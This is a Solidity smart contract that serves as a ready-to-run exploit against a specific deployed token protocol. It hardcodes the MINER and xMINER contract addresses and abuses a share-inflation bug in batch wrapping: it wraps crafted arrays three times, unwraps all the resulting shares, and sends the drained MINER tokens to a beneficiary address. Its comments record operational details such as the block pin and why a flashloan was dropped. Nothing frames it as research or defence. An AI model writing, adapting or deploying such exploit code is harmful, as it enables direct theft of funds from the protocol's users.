// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface IERC20X {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

/// @notice EX-172 one-shot executor for the xMINER batch-wrap share-inflation bug.
/// Requires the caller/owner to fund the contract with a tiny MINER dust amount
/// (>= 3 * 1400 * 1e6 wei = 4.2e9 wei = 4.2e-9 MINER). Does NOT use a flashloan
/// because all available MINER/WETH Uni V3 pools have liquidity()==0 and flash() reverts 'L'.
contract MinerExecutor {
    address public immutable owner;
    address public immutable beneficiary;

    address constant MINER  = 0x23CbB9F0de3258DE03baaD2BCeA4FCCC55233af0;
    address constant XMINER = 0x335D87736b4693E5ED3e5C4f6C737A5a87aFA029;

    uint256 public constant BATCHES = 3;
    uint256 public constant N       = 1400;
    uint256 public constant ELEMENT = 1_000_000; // >= MINER._nextTokenId (50897 at pin 26702457)

    event AttackResult(uint256 sharesMinted, uint256 minerReceived, uint256 minerSent);

    constructor(address _beneficiary) {
        require(_beneficiary != address(0), "beneficiary=0");
        owner = msg.sender;
        beneficiary = _beneficiary;
    }

    /// @notice Executes approve + 3 batch wraps + unwrap all shares, then sends all MINER to beneficiary.
    function attack() external {
        require(msg.sender == owner, "owner only");
        require(MINER.code.length > 0 && XMINER.code.length > 0, "code missing");
        require(IERC20X(MINER).approve(XMINER, type(uint256).max), "approve");

        uint256[] memory arr = new uint256[](N);
        for (uint256 i = 0; i < N; i++) arr[i] = ELEMENT;

        for (uint256 k = 0; k < BATCHES; k++) {
            (bool ok, bytes memory ret) = XMINER.call(abi.encodeWithSelector(bytes4(0x84c8a0b5), arr));
            if (!ok) assembly { revert(add(ret, 32), mload(ret)) }
        }

        uint256 shares = IERC20X(XMINER).balanceOf(address(this));
        require(shares > 0, "no shares");
        (bool ok2, bytes memory ret2) = XMINER.call(abi.encodeWithSelector(bytes4(0xde0e9a3e), shares));
        if (!ok2) assembly { revert(add(ret2, 32), mload(ret2)) }

        uint256 bal = IERC20X(MINER).balanceOf(address(this));
        require(bal > 0, "no MINER");
        require(IERC20X(MINER).transfer(beneficiary, bal), "transfer");
        emit AttackResult(shares, bal, bal);
    }

    /// @notice Recover a token if a separate dust-funding tx landed but attack reverted.
    function sweep(address token) external {
        require(msg.sender == owner, "owner only");
        uint256 b = IERC20X(token).balanceOf(address(this));
        if (b > 0) require(IERC20X(token).transfer(owner, b), "sweep");
    }
}
